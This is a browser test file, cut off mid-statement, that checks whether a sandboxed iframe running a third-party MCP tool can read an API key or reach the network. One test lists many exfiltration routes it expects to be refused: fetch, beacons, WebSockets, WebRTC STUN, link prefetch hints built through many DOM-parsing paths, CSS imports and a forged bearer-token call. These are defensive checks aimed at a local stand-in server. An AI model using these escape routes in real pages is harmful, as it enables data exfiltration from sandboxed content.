// The proof of the closed frame, in a real browser, against the fake MCP server. Nothing leaves this computer.
//
// The third-party tool runs in its frame and lists the tools of the server; from inside the frame, as the tool itself
// could try, the key cannot be read and nothing but the chosen server can be reached; then a user reads assets, opens a
// studio by the address the server gave, and follows the link to the documentation of a tool.
import assert from 'node:assert/strict'
import { rmSync } from 'node:fs'
import test from 'node:test'
import { setTimeout as wait } from 'node:timers/promises'
import { build, settingsOf } from '../root.mjs'
import { temporaryFolder } from '../temporary.mjs'
import { findChrome, startChrome } from './chrome.mjs'
import { startSite } from './site.mjs'

// Not the form of a real key: it opens nothing anywhere.
const KEY = ['trial', 'key', 'of', 'the', 'explorer', '4f9a2c7e'].join('-')
const TOKEN = ['one', 'time', 'token', '81c3e5d7a9'].join('-')

/** The whole trial, in milliseconds. A little before, the browser is closed: the trial then fails at once. */
const TIMEOUT = 240_000
/** The time the page of the trial gives to the server, in milliseconds: shorter than the real one, to see it end. */
const PATIENCE = 8000

/**
 * Written in a page: a peer connection that asks the outside for its address, as a script that wants out would.
 * `scope` is the window whose constructor is used.
 */
const PEER = `async (scope, servers) => {
	const peer = new scope.RTCPeerConnection({ iceServers: [{ urls: servers }] })
	peer.createDataChannel('out')
	await peer.setLocalDescription(await peer.createOffer())
	await new Promise((resolve) => {
		peer.onicegatheringstatechange = () => peer.iceGatheringState === 'complete' && resolve()
		setTimeout(resolve, 3000)
	})
	peer.close()
	return 'gathered'
}`

test('the third-party tool is closed in its frame', { timeout: TIMEOUT }, async (t) => {
	const program = findChrome()
	assert.ok(program, 'no Chrome in PATH: this trial needs the browser of the computer')
	const out = temporaryFolder('gfx-page-')
	t.after(() => rmSync(out, { recursive: true, force: true }))
	let folder = out
	const site = await startSite({
		folder: () => folder,
		keys: { [KEY]: ['read', 'write'] },
		answers: (studio) => ({
			studio_open: () => ({
				job: { id: 'stu_1', kind: 'studio', status: 'waiting_user', progress: null },
				url: `${studio}/embed/studio/a1/?token=${TOKEN}&tab=texture&save=1`,
				opened: 'link',
				expires_at: '2026-12-27T10:00:00Z',
				warnings: []
			})
		})
	})
	t.after(() => site.close())
	const place = { server: '/mcp', docs: '/mcp-docs/', studioOrigins: [site.studio] }
	const built = build({ ...place, out, timeout: PATIENCE })

	const chrome = await startChrome(program)
	// The browser never outlives the trial: closed when it ends, and before the time given to the trial runs out.
	const watchdog = setTimeout(() => void chrome.close(), TIMEOUT - 15_000)
	t.after(async () => {
		clearTimeout(watchdog)
		await chrome.close()
	})
	const { send, sessionId } = chrome
	const contexts = []
	const violations = []
	const targets = []
	chrome.on((message) => {
		if (message.method === 'Runtime.executionContextCreated')
			contexts.push({ ...message.params.context, sessionId: message.sessionId })
		if (
			message.method === 'Log.entryAdded' &&
			/Content Security Policy/.test(message.params.entry.text)
		)
			violations.push(message.params.entry.text)
		if (/^Target\.target(?:Created|InfoChanged)$/.test(message.method))
			targets.push(message.params.targetInfo)
		if (message.method === 'Target.attachedToTarget') {
			const child = message.params.sessionId
			send('Runtime.enable', {}, child)
			send('Log.enable', {}, child)
			send('Runtime.runIfWaitingForDebugger', {}, child)
		}
	})
	await send('Target.setDiscoverTargets', { discover: true })
	for (const domain of ['Runtime', 'Log', 'Page']) await send(`${domain}.enable`, {}, sessionId)
	await send(
		'Target.setAutoAttach',
		{ autoAttach: true, waitForDebuggerOnStart: true, flatten: true },
		sessionId
	)

	/** Runs an expression in the page, or in another context of it, as a gesture of the user. */
	const run = async (expression, context) => {
		const { result, exceptionDetails } = await send(
			'Runtime.evaluate',
			{
				expression,
				contextId: context?.id,
				awaitPromise: true,
				returnByValue: true,
				userGesture: true
			},
			context?.sessionId ?? sessionId
		)
		if (exceptionDetails)
			throw new Error(exceptionDetails.exception?.description ?? exceptionDetails.text)
		return result.value
	}
	const until = async (what, read, wanted = Boolean, seconds = 15) => {
		let last
		for (let i = 0; i < seconds * 10; i++) {
			try {
				last = await read()
				if (wanted(last)) return last
			} catch (error) {
				last = String(error)
			}
			await wait(100)
		}
		assert.fail(`${what}: ${JSON.stringify(last)}`)
	}
	/** The context of the closed frame: the one whose document is frame.html. */
	const frameContext = () =>
		until('the closed frame', async () => {
			for (const context of contexts.toReversed()) {
				const title = await run('document.title', context).catch(() => '')
				if (title.includes('closed frame')) return context
			}
		})
	const connect = async () => {
		await run(`(() => {
			const field = document.getElementById('key')
			field.value = ${JSON.stringify(KEY)}
			document.getElementById('connection').requestSubmit()
		})()`)
		const frame = await frameContext()
		await until('the list of the tools', () =>
			run(`document.querySelectorAll('.mcpi-pick').length`, frame)
		)
		return frame
	}

	await send(
		'Emulation.setDeviceMetricsOverride',
		{ width: 1280, height: 900, deviceScaleFactor: 1, mobile: false },
		sessionId
	)
	await send('Page.navigate', { url: `${site.origin}/index.html?lang=en` }, sessionId)
	await until('the page', () => run(`document.getElementById('status')?.textContent`))
	let frame = await connect()

	await t.test('the tool lists the tools the server gave', async () => {
		const served = site.manifest.tools
			.filter((tool) => tool.runs === 'hosted' && tool.availability !== 'planned')
			.map((tool) => tool.name)
		const shown = await run(
			`[...document.querySelectorAll('.mcpi-pick')].map((pick) => pick.textContent)`,
			frame
		)
		assert.deepEqual(shown.toSorted(), served.toSorted())
		assert.ok(
			await run(`document.querySelector('.mcpi-pick').getClientRects().length`, frame),
			'the list is hidden'
		)
		assert.equal(
			await run(`document.getElementById('status').textContent`),
			`${served.length} tools read from the server.`
		)
	})

	await t.test('the frame is closed: attributes and policies', async () => {
		assert.equal(
			await run(`document.getElementById('frame').getAttribute('sandbox')`),
			'allow-scripts'
		)
		assert.equal(
			await run(`document.getElementById('frame').getAttribute('referrerpolicy')`),
			'no-referrer'
		)
		assert.equal(await run(`document.querySelectorAll('iframe').length`), 1)
		const policy = (context) =>
			run(
				`document.querySelector('meta[http-equiv="Content-Security-Policy"]').content`,
				context
			)
		assert.equal(await policy(), built.hostPolicy)
		assert.equal(await policy(frame), built.framePolicy)
		assert.equal(await run('self.origin', frame), 'null')
		const closed = await run(
			`(() => {
				const refused = (read) => { try { read(); return false } catch { return true } }
				return {
					localStorage: refused(() => localStorage.length),
					sessionStorage: refused(() => sessionStorage.length),
					cookie: refused(() => document.cookie),
					parentDocument: refused(() => parent.document.title),
					parentAddress: refused(() => parent.location.href),
					parentKey: refused(() => parent.document.getElementById('key').value)
				}
			})()`,
			frame
		)
		for (const [name, refused] of Object.entries(closed))
			assert.ok(refused, `${name} is readable from the frame`)
		assert.deepEqual(violations, [], 'the tool breaks the policy of its frame')
	})

	await t.test('a user reads assets with an example of the contract', async () => {
		await run(
			`[...document.querySelectorAll('.mcpi-pick')].find((pick) => pick.textContent === 'asset_search').click()`,
			frame
		)
		const pane = `document.querySelector('.mcpi-pane[data-item="asset_search"]')`
		await until('the sheet of asset_search', () =>
			run(`Boolean(${pane}?.querySelector('.mcpi-chip'))`, frame)
		)
		assert.equal(
			await run(`${pane}.querySelector('.gfx-doc').textContent`, frame),
			'Documentation'
		)
		await run(
			`${pane}.querySelector('.mcpi-chip').click(); ${pane}.querySelector('.mcpi-run').click()`,
			frame
		)
		const answer = await until('the answer of asset_search', () =>
			run(`${pane}.querySelector('.mcpi-res').textContent`, frame)
		)
		assert.match(answer, /asset_id/)
	})

	await t.test('the key goes to the server, by the page, and never to the frame', async () => {
		assert.ok(site.sent.length > 1)
		for (const { headers } of site.sent) assert.equal(headers.authorization, `Bearer ${KEY}`)
		// The debugger of the tool shows every request it saw, with its headers.
		await run(`[...document.querySelectorAll('.mcpi-tab')].at(-1).click()`, frame)
		await wait(300)
		const seen = await run(
			`document.documentElement.outerHTML + JSON.stringify(performance.getEntries()) + location.href + document.referrer + name`,
			frame
		)
		assert.ok(seen.length > 1000)
		assert.ok(!seen.includes(KEY), 'the key is in the frame')
		assert.ok(
			!/authorization/i.test(await run(`document.body.innerText`, frame)),
			'the frame saw the header of the key'
		)
		// Nor in the page outside of its memory: no address, no storage, no attribute, no field.
		const kept = await run(
			`location.href + document.documentElement.outerHTML + document.getElementById('key').value +
				JSON.stringify({ ...localStorage }) + JSON.stringify({ ...sessionStorage }) + document.cookie`
		)
		assert.ok(!kept.includes(KEY), 'the page keeps the key somewhere else than in its memory')
		await run(`[...document.querySelectorAll('.mcpi-tab')][0].click()`, frame)
	})

	await t.test('the frame reaches nothing but the chosen server', async () => {
		const outside = site.outside.origin
		// First, what an open page does: this trial must be able to see a peer connection ask the outside.
		const { targetId } = await send('Target.createTarget', { url: 'about:blank' })
		const open = await send('Target.attachToTarget', { targetId, flatten: true })
		await send(
			'Runtime.evaluate',
			{
				expression: `(${PEER})(window, ${JSON.stringify(site.outside.stun)})`,
				awaitPromise: true
			},
			open.sessionId
		)
		await send('Target.closeTarget', { targetId })
		t.diagnostic(
			`an open page sent ${site.outside.datagrams.length} datagram(s) to the outside`
		)
		assert.ok(
			site.outside.datagrams.length > 0,
			'this browser sends nothing for a peer connection: the trial cannot tell whether the frame may'
		)
		site.outside.datagrams.length = 0
		site.outside.connections.length = 0

		const before = site.sent.length
		const tried = await run(
			`(async () => {
				const outside = ${JSON.stringify(outside)}
				const result = {}
				const attempt = async (name, action) => {
					try { result[name] = String(await action()) } catch (error) { result[name] = 'refused: ' + error.name }
				}
				const loaded = (element, set) => new Promise((resolve) => {
					element.onload = () => resolve('loaded')
					element.onerror = () => resolve('refused')
					set(element)
					document.head.append(element)
					setTimeout(() => resolve('refused'), 1500)
				})
				await attempt('bridge', () => fetch(outside + '/bridge').then((answer) => answer.status))
				await attempt('xhr', () => new Promise((resolve) => {
					const request = new XMLHttpRequest()
					request.onload = () => resolve('loaded')
					request.onerror = () => resolve('refused')
					request.open('GET', outside + '/xhr')
					request.send()
				}))
				await attempt('beacon', () => navigator.sendBeacon(outside + '/beacon', 'x') ? 'sent' : 'refused')
				await attempt('socket', () => new Promise((resolve) => {
					const socket = new WebSocket(outside.replace('http', 'ws') + '/socket')
					socket.onopen = () => resolve('opened')
					socket.onerror = () => resolve('refused')
				}))
				await attempt('events', () => new Promise((resolve) => {
					const source = new EventSource(outside + '/events')
					source.onopen = () => resolve('opened')
					source.onerror = () => { source.close(); resolve('refused') }
				}))
				await attempt('image', () => loaded(new Image(), (image) => { image.src = outside + '/image' }))
				await attempt('script', () => loaded(document.createElement('script'), (script) => { script.src = outside + '/script' }))
				await attempt('sheet', () => loaded(document.createElement('link'), (link) => { link.rel = 'stylesheet'; link.href = outside + '/sheet' }))
				await attempt('frame', () => loaded(document.createElement('iframe'), (frame) => { frame.src = outside + '/frame' }))
				await attempt('innerFetch', async () => {
					const inner = document.createElement('iframe')
					document.body.append(inner)
					return inner.contentWindow.fetch(outside + '/inner-fetch').then(() => 'loaded')
				})
				await attempt('form', () => {
					const form = document.createElement('form')
					form.action = outside + '/form'
					form.method = 'post'
					form.target = '_blank'
					document.body.append(form)
					form.submit()
					return 'asked'
				})
				await attempt('popup', () => window.open(outside + '/popup') ? 'opened' : 'refused')
				await attempt('top', () => { top.location = outside + '/top'; return 'asked' })
				const stun = ${JSON.stringify(site.outside.stun)}
				await attempt('peer', () => (${PEER})(window, stun))
				await attempt('innerPeer', () => {
					const inner = document.createElement('iframe')
					document.body.append(inner)
					return (${PEER})(inner.contentWindow, stun)
				})
				// A hint to connect early or to load a page ahead is followed by the browser whatever the policy says:
				// the frame must not be able to make one. Every way to get such an element is tried.
				const XHTML = document.documentElement.namespaceURI
				const hint = '<link rel="prerender" href="' + outside + '/hint-text">'
				const routes = {
					createElement: () => document.createElement('link'),
					upperCase: () => document.createElement('LINK'),
					createElementNS: () => document.createElementNS(XHTML, 'link'),
					prefixed: () => document.createElementNS(XHTML, 'x:link'),
					createDocument: () => document.implementation.createDocument(XHTML, 'link').documentElement,
					otherDocument: () => document.implementation.createHTMLDocument('x').createElement('link'),
					newDocument: () => new Document().createElementNS(XHTML, 'link'),
					innerHTML: () => { const holder = document.createElement('div'); holder.innerHTML = hint; return holder.firstChild },
					outerHTML: () => { const holder = document.createElement('div'); holder.append(document.createElement('p')); holder.firstChild.outerHTML = hint; return holder.firstChild },
					insertAdjacentHTML: () => { const holder = document.createElement('div'); holder.insertAdjacentHTML('beforeend', hint); return holder.firstChild },
					template: () => { const holder = document.createElement('template'); holder.innerHTML = hint; return holder.content.firstChild },
					parser: () => new DOMParser().parseFromString(hint, 'text/html').querySelector('link'),
					xmlParser: () => new DOMParser().parseFromString('<link xmlns="' + XHTML + '"/>', 'application/xhtml+xml').documentElement,
					fragment: () => document.createRange().createContextualFragment(hint).firstChild,
					setHTMLUnsafe: () => { const holder = document.createElement('div'); holder.setHTMLUnsafe(hint); return holder.firstChild },
					setHTML: () => { const holder = document.createElement('div'); holder.setHTML(hint); return holder.firstChild },
					parseHTMLUnsafe: () => Document.parseHTMLUnsafe(hint).querySelector('link'),
					parseHTML: () => Document.parseHTML(hint).querySelector('link'),
					write: () => { const other = document.implementation.createHTMLDocument('x'); other.write(hint); return other.querySelector('link') },
					execCommand: () => { const holder = document.createElement('div'); holder.contentEditable = 'true'; document.body.append(holder); holder.focus(); document.execCommand('insertHTML', false, hint); return holder.querySelector('link') },
					transform: () => new XSLTProcessor().transformToFragment(document, document).firstChild,
					ownElement: () => {
						class Hint extends HTMLLinkElement {}
						customElements.define('gfx-hint', Hint, { extends: 'link' })
						return new Hint()
					},
					innerFrame: () => { const inner = document.createElement('iframe'); document.body.append(inner); return inner.contentDocument.createElement('link') }
				}
				result.hints = {}
				for (const [name, make] of Object.entries(routes)) {
					try {
						const made = make()
						if (!(made instanceof Element) || made.localName !== 'link') throw new Error('no link')
						for (const rel of ['dns-prefetch', 'preconnect', 'prefetch', 'prerender', 'preload', 'modulepreload']) {
							const link = made.cloneNode()
							link.rel = rel
							if (rel === 'preload') link.as = 'fetch'
							link.href = outside + '/hint-' + name + '-' + rel
							document.head.append(link)
						}
						result.hints[name] = 'made'
					} catch (error) {
						result.hints[name] = 'refused: ' + error.name
					}
				}
				// What a page may still write: a link that is already there, none; a rule of a sheet that names an address.
				await attempt('sheetRule', () => {
					const sheet = [...document.styleSheets].at(-1)
					sheet.insertRule('@import url("' + outside + '/hint-import")', 0)
					sheet.insertRule('html { background-image: url("' + outside + '/hint-background") }', sheet.cssRules.length)
					return 'asked'
				})
				await new Promise((resolve) => setTimeout(resolve, 1500))
				await attempt('ping', () => {
					const link = document.createElement('a')
					link.href = '#gfx'
					link.ping = outside + '/ping'
					link.setAttribute('ping', outside + '/ping')
					document.body.append(link)
					link.click()
					return 'asked'
				})
				await attempt('spend', () => fetch(${JSON.stringify(`${site.origin}/mcp`)}, {
					method: 'POST',
					headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream', authorization: 'Bearer stolen' },
					body: JSON.stringify({ jsonrpc: '2.0', id: 77, method: 'tools/call', params: { name: 'generation_start', arguments: {} } })
				}).then((answer) => answer.text()))
				await attempt('other', () => fetch(${JSON.stringify(`${site.origin}/index.html`)}).then((answer) => answer.status))
				return result
			})()`,
			frame
		)
		await wait(500)
		t.diagnostic(
			JSON.stringify({
				tried,
				hits: site.outside.hits,
				connections: site.outside.connections.length,
				datagrams: site.outside.datagrams
			})
		)
		assert.deepEqual(site.outside.hits, [], JSON.stringify(tried))
		// Not a request, and not a connection either: a hint to connect early would open one without asking anything.
		assert.deepEqual(site.outside.connections, [], 'a connection was opened to the outside')
		// Nor a datagram: no peer connection asked the outside for anything.
		assert.deepEqual(site.outside.datagrams, [], 'a peer connection reached the outside')
		assert.match(tried.peer, /^refused/, `peer: ${tried.peer}`)
		for (const [route, made] of Object.entries(tried.hints))
			assert.match(made, /^refused/, `a hint to the outside was made by ${route}`)
		// An inner frame says "loaded" even when the browser refused its address: the outside, above, tells the truth.
		for (const name of [
			'bridge',
			'xhr',
			'socket',
			'events',
			'image',
			'script',
			'sheet',
			'innerFetch',
			'popup',
			'top',
			'other'
		])
			assert.match(tried[name], /^refused/, `${name}: ${tried[name]}`)
		// A tool that spends is answered by the page: the server never hears of it.
		assert.match(tried.spend, /"isError":true/)
		assert.equal(site.sent.length, before)
		// No tab or window was opened; an inner frame keeps the name of the address the browser refused to load.
		assert.deepEqual(
			targets
				.filter((target) => target.url.startsWith(outside))
				.map((target) => target.type)
				.filter((type) => type !== 'iframe'),
			[]
		)
		// The same, said by the browser: every attempt above broke the policy of the frame.
		assert.ok(violations.length >= 4, violations.join('\n'))
	})

	await t.test(
		'what the policy alone does to a peer connection is measured, and not relied on',
		async () => {
			// The frame is closed to peer connections by its bridge, proved above. Its policy says `webrtc 'block'` too:
			// this says whether the browser of the trial applies that directive, written in a page or sent as a header.
			// A browser that does not apply it changes nothing to what is proved: the result is printed, not required.
			const stun = JSON.stringify(site.outside.stun)
			site.outside.datagrams.length = 0
			const written = await run(
				`(${PEER})(window, ${stun}).catch((error) => 'refused: ' + error.name)`
			)
			await wait(300)
			const inPage = site.outside.datagrams.length
			site.outside.datagrams.length = 0
			const { targetId } = await send('Target.createTarget', {
				url: `${site.origin}/policy-probe`
			})
			const probe = await send('Target.attachToTarget', { targetId, flatten: true })
			const evaluate = async (expression) =>
				(
					await send(
						'Runtime.evaluate',
						{ expression, awaitPromise: true, returnByValue: true },
						probe.sessionId
					)
				).result.value
			await until('the probe', () =>
				evaluate(
					`location.pathname === '/policy-probe' && document.readyState === 'complete'`
				)
			)
			const sent = await evaluate(
				`(${PEER})(window, ${stun}).catch((error) => 'refused: ' + error.name)`
			)
			await wait(300)
			const byHeader = site.outside.datagrams.length
			await send('Target.closeTarget', { targetId })
			site.outside.datagrams.length = 0
			t.diagnostic(
				`webrtc 'block' written in the page: ${written}, ${inPage} datagram(s) sent; ` +
					`sent as a header: ${sent}, ${byHeader} datagram(s) sent`
			)
			assert.equal(await run(`document.getElementById('frame') !== null`), true)
		}
	)

	await t.test(
		'a studio opens by the address the server gave, kept out of the frame',
		async () => {
			await run(
				`[...document.querySelectorAll('.mcpi-pick')].find((pick) => pick.textContent === 'studio_open').click()`,
				frame
			)
			const pane = `document.querySelector('.mcpi-pane[data-item="studio_open"]')`
			await until('the sheet of studio_open', () =>
				run(`Boolean(${pane}?.querySelector('.mcpi-chip'))`, frame)
			)
			await run(
				`(() => {
				const pane = ${pane}
				pane.querySelector('.mcpi-chip').click()
				const field = pane.querySelector('input')
				field.value = 'a1'
				field.dispatchEvent(new Event('input', { bubbles: true }))
				field.dispatchEvent(new Event('change', { bubbles: true }))
				pane.querySelector('.mcpi-run').click()
			})()`,
				frame
			)
			const href = await until('the link to the studio', () =>
				run(
					`document.getElementById('studio').hidden ? '' : document.getElementById('studio-link').href`
				)
			)
			assert.equal(href, `${site.studio}/embed/studio/a1/?token=${TOKEN}&tab=texture&save=1`)
			assert.deepEqual(
				await run(
					`(({ rel, referrerPolicy, target }) => ({ rel, referrerPolicy, target }))(document.getElementById('studio-link'))`
				),
				{ rel: 'noopener noreferrer', referrerPolicy: 'no-referrer', target: '_blank' }
			)
			const answer = await until('the answer of studio_open', () =>
				run(`${pane}.querySelector('.mcpi-res').textContent`, frame)
			)
			// The frame reads a handle; the page says where it leads.
			assert.match(answer, /link:\d+/)
			const inFrame = await run(`document.documentElement.outerHTML`, frame)
			assert.ok(!inFrame.includes(TOKEN), 'the token is in the frame')
			assert.ok(!inFrame.includes(site.studio), 'the address of the studio is in the frame')
			const listed = await run(
				`[...document.querySelectorAll('#links-list li')].map((line) => [line.querySelector('code').textContent, line.querySelector('a')?.href ?? null])`
			)
			assert.deepEqual(listed, [[/link:\d+/.exec(answer)[0], href]])
			const call = site.sent.findLast(({ body }) => body.includes('"studio_open"'))
			assert.deepEqual(JSON.parse(call.body).params.arguments.settings, { light: 'sunset' })
		}
	)

	await t.test('a studio in its tab has no way back to the page', async () => {
		await run(`document.getElementById('studio-link').click()`)
		const { targetId } = await until('the studio in its tab', () =>
			targets.findLast(({ type, url }) => type === 'page' && url.startsWith(site.studio))
		)
		const tab = await send('Target.attachToTarget', { targetId, flatten: true })
		const inStudio = async (expression) =>
			(
				await send(
					'Runtime.evaluate',
					{ expression, awaitPromise: true, returnByValue: true },
					tab.sessionId
				)
			).result.value
		await until('the page of the studio', () =>
			inStudio(`document.readyState === 'complete' && Boolean(document.querySelector('h1'))`)
		)
		// The studio of the trial is isolated as the real one is.
		assert.equal(await inStudio('crossOriginIsolated'), true)
		assert.equal(await inStudio('opener === null'), true)
		assert.equal(await inStudio('document.referrer'), '')
		await send('Target.closeTarget', { targetId })
	})

	await t.test('the button of the page makes the frame read the asset again', async () => {
		const calls = () => site.sent.filter(({ body }) => body.includes('"tools/call"'))
		const before = calls().length
		// The words of a studio that saved, from the page itself or from the frame: nobody listens.
		const saved = JSON.stringify({ source: 'gripforge-studio', type: 'saved', assetId: 'a1' })
		await run(`postMessage(${saved}, location.origin)`)
		await run(`parent.postMessage(${saved}, '*')`, frame)
		await wait(500)
		assert.equal(calls().length, before)

		// A value left in the form by the user must not make it read another version.
		await run(
			`(() => {
				[...document.querySelectorAll('.mcpi-pick')].find((pick) => pick.textContent === 'asset_get').click()
				document.querySelector('.mcpi-pane[data-item="asset_get"] [data-field="version"]').value = '1'
				;[...document.querySelectorAll('.mcpi-tab')].at(-1).click()
			})()`,
			frame
		)
		assert.equal(
			await run(`document.getElementById('studio-reread').textContent`),
			'Read the asset again'
		)
		const status = () => run(`document.getElementById('status').textContent`)
		await run(`document.getElementById('studio-reread').click()`)
		await until('the asset read again', async () => calls().length > before)
		await until('what the page says of it', status, (text) =>
			/^The asset is being read/.test(text)
		)
		// One click, one reading: nothing asks again by itself.
		await wait(3000)
		const [call, ...others] = calls().slice(before)
		assert.deepEqual(others, [])
		assert.deepEqual(JSON.parse(call.body).params.name, 'asset_get')
		assert.deepEqual(JSON.parse(call.body).params.arguments, { asset_id: 'a1' })
		assert.equal(call.headers.authorization, `Bearer ${KEY}`)
		const pane = `document.querySelector('.mcpi-pane[data-item="asset_get"]')`
		const answer = await until('the answer of asset_get', () =>
			run(`${pane}?.querySelector('.mcpi-res')?.textContent`, frame)
		)
		assert.match(answer, /asset_id/)
		const inFrame = await run(`document.documentElement.outerHTML`, frame)
		for (const kept of [TOKEN, site.studio, KEY])
			assert.ok(!inFrame.includes(kept), `the frame read ${kept}`)
		assert.equal(
			await run(`document.getElementById('frame').getAttribute('sandbox')`),
			'allow-scripts'
		)

		// Fifty clicks at once: one reading now, one after the pause of the frame, and no more.
		const once = calls().length
		await run(`for (let i = 0; i < 50; i++) document.getElementById('studio-reread').click()`)
		// The second one waits, and the page does not say that it was read.
		await until('a reading that waits', status, (text) => /will be read again/.test(text))
		assert.equal(calls().length - once, 1)
		await until('the second reading', status, (text) => /^The asset is being read/.test(text))
		await wait(4000)
		assert.equal(calls().length - once, 2)
		// Back to the sheet the next steps look at.
		await run(
			`[...document.querySelectorAll('.mcpi-pick')].find((pick) => pick.textContent === 'studio_open').click()`,
			frame
		)
	})

	await t.test('each tool leads to its documentation page, opened by the page', async () => {
		// A real click, as a user does it: the page may then open a tab.
		const at = await run(
			`(() => {
				const button = [...document.querySelectorAll('.mcpi-pane[data-item="studio_open"] .gfx-doc')]
					.find((shown) => shown.getClientRects().length)
				button.scrollIntoView({ block: 'center' })
				const { x, y, width, height } = button.getBoundingClientRect()
				return { x: x + width / 2, y: y + height / 2 }
			})()`,
			frame
		)
		const corner = await run(
			`(() => {
				document.getElementById('frame').scrollIntoView({ block: 'start' })
				const { x, y } = document.getElementById('frame').getBoundingClientRect()
				return { x, y }
			})()`
		)
		// The browser finds what is under the mouse from what it last drew: it must have drawn the scrolled page, in front.
		await send('Page.bringToFront', {}, sessionId)
		const drawn =
			'new Promise((done) => requestAnimationFrame(() => requestAnimationFrame(() => done(true))))'
		for (const context of [frame, undefined]) await run(drawn, context)
		for (const type of ['mousePressed', 'mouseReleased'])
			await send(
				'Input.dispatchMouseEvent',
				{ type, x: corner.x + at.x, y: corner.y + at.y, button: 'left', clickCount: 1 },
				sessionId
			)
		const address = `${site.origin}/mcp-docs/studio_open/`
		assert.equal(
			await until('the link', () => run(`document.getElementById('doc-link').href`)),
			address
		)
		await until('the documentation page', async () => site.docs.length)
		assert.deepEqual(site.docs, ['/mcp-docs/studio_open/'])
		// A name the server did not list gets no page, whatever the frame asks.
		await run(
			`(() => {
				const item = document.createElement('div')
				item.className = 'mcpi-item'
				const title = document.createElement('h3')
				title.append(Object.assign(document.createElement('code'), { textContent: 'unknown_tool' }))
				item.append(title, Object.assign(document.createElement('div'), { className: 'mcpi-actions' }))
				document.body.append(item)
				return new Promise((resolve) => setTimeout(() => { item.querySelector('.gfx-doc').click(); item.remove(); resolve() }, 100))
			})()`,
			frame
		)
		await wait(300)
		assert.equal(await run(`document.getElementById('doc-link').href`), address)
		assert.deepEqual(site.docs, ['/mcp-docs/studio_open/'])
	})

	await t.test('a tool that writes is shown, and not run', async () => {
		await run(
			`[...document.querySelectorAll('.mcpi-pick')].find((pick) => pick.textContent === 'asset_publish').click()`,
			frame
		)
		const pane = `document.querySelector('.mcpi-pane[data-item="asset_publish"]')`
		await until('the sheet of asset_publish', () =>
			run(`Boolean(${pane}?.querySelector('.gfx-agent-only'))`, frame)
		)
		assert.equal(await run(`${pane}.querySelector('.mcpi-run').disabled`, frame), true)
		assert.ok(!site.sent.some(({ body }) => body.includes('"asset_publish"')))
	})

	await t.test('a frame that leaves its page is closed, and the key forgotten', async () => {
		await run(
			`void (location.href = ${JSON.stringify(`${site.outside.origin}/leave`)})`,
			frame
		).catch(() => {})
		await until('the page to close the frame', () =>
			run(`document.getElementById('frame') === null`)
		)
		assert.deepEqual(site.outside.hits, [])
		const before = site.sent.length
		await wait(300)
		assert.equal(site.sent.length, before)
		assert.match(
			await run(`document.getElementById('status').textContent`),
			/closed and the key forgotten/
		)
	})

	await t.test('a frame cannot be moved to another address of the site either', async () => {
		frame = await connect()
		const before = site.pages.length
		await run(
			`void (location.href = ${JSON.stringify(`${site.origin}/elsewhere.html`)})`,
			frame
		).catch(() => {})
		await until('the page to close the frame', () =>
			run(`document.getElementById('frame') === null`)
		)
		await wait(300)
		assert.deepEqual(
			site.pages.slice(before),
			[],
			'the frame asked the site for another address'
		)
		assert.match(
			await run(`document.getElementById('status').textContent`),
			/closed and the key forgotten/
		)
	})

	await t.test('"Forget the key" closes everything', async () => {
		frame = await connect()
		await run(`document.getElementById('forget').click()`)
		assert.equal(await run(`document.getElementById('frame')`), null)
		assert.equal(await run(`document.getElementById('status').textContent`), 'Not connected.')
	})

	/** In the sheet of studio_open, an asset and a click on "Run". */
	const openStudio = async () => {
		const pane = `document.querySelector('.mcpi-pane[data-item="studio_open"]')`
		await run(
			`[...document.querySelectorAll('.mcpi-pick')].find((pick) => pick.textContent === 'studio_open').click()`,
			frame
		)
		await until('the sheet of studio_open', () =>
			run(`Boolean(${pane}?.querySelector('.mcpi-run'))`, frame)
		)
		await run(
			`(() => {
				const field = ${pane}.querySelector('[data-field="asset_id"]')
				field.value = 'a1'
				field.dispatchEvent(new Event('input', { bubbles: true }))
				${pane}.querySelector('.mcpi-run').click()
			})()`,
			frame
		)
		return pane
	}
	const isOpening = (body) => body.includes('"studio_open"')
	const openings = () => site.sent.filter(({ body }) => isOpening(body)).length

	await t.test(
		'an answer of a connection that was replaced or forgotten changes nothing',
		async () => {
			for (const replaced of [true, false]) {
				frame = await connect()
				let answer = () => {}
				site.gate.hold = (body) =>
					isOpening(body) ? new Promise((resolve) => (answer = resolve)) : undefined
				const before = openings()
				await openStudio()
				await until('the call of the first connection', async () => openings() > before)
				if (replaced) frame = await connect()
				else await run(`document.getElementById('forget').click()`)
				answer()
				await wait(700)
				site.gate.hold = () => undefined
				assert.equal(await run(`document.getElementById('studio').hidden`), true)
				assert.equal(await run(`document.getElementById('links').hidden`), true)
				const read = () =>
					site.sent.filter(({ body }) => body.includes('"asset_get"')).length
				const once = read()
				await run(`document.getElementById('studio-reread').click()`)
				await wait(300)
				assert.equal(read(), once)
				const said = await run(`document.getElementById('status').textContent`)
				assert.match(said, replaced ? /tools read from the server/ : /^Not connected\.$/)
			}
		}
	)

	await t.test(
		'a silent server is given up, the page says it, and the next call works',
		async () => {
			frame = await connect()
			let answer = () => {}
			site.gate.hold = (body) =>
				isOpening(body) ? new Promise((resolve) => (answer = resolve)) : undefined
			const pane = await openStudio()
			await until(
				'the end of the wait',
				() => run(`document.getElementById('status').textContent`),
				(text) => /did not answer within 8 seconds/.test(text)
			)
			await until('the button again', () =>
				run(`!${pane}.querySelector('.mcpi-run').disabled`, frame)
			)
			assert.match(
				await run(`${pane}.querySelector('.mcpi-res').textContent`, frame),
				/did not answer within 8 seconds/
			)
			answer()
			site.gate.hold = () => undefined
			assert.equal(await run(`document.getElementById('studio').hidden`), true)
			await openStudio()
			await until('the studio, at the next call', () =>
				run(`!document.getElementById('studio').hidden`)
			)
		}
	)

	await t.test(
		'"Cancel" gives the call up: no studio, and no word of a silent server',
		async () => {
			frame = await connect()
			let answer = () => {}
			site.gate.hold = (body) =>
				isOpening(body) ? new Promise((resolve) => (answer = resolve)) : undefined
			const before = openings()
			const pane = await openStudio()
			await until('the call', async () => openings() > before)
			const givenUp = () => site.givenUp.filter(isOpening).length
			const already = givenUp()
			// "Cancel" stands next to the button for the time of the call.
			await run(`${pane}.querySelector('.mcpi-run').nextElementSibling.click()`, frame)
			await until('the request given up', async () => givenUp() > already)
			answer()
			site.gate.hold = () => undefined
			// The other way to cancel, the one of the next protocol: the client gives its own request up.
			site.gate.hold = (body) =>
				isOpening(body) ? new Promise((resolve) => (answer = resolve)) : undefined
			const [asked, ended] = [openings(), givenUp()]
			await run(
				`(() => {
				const cancel = new AbortController()
				fetch(${JSON.stringify(`${site.origin}/mcp`)}, {
					method: 'POST',
					signal: cancel.signal,
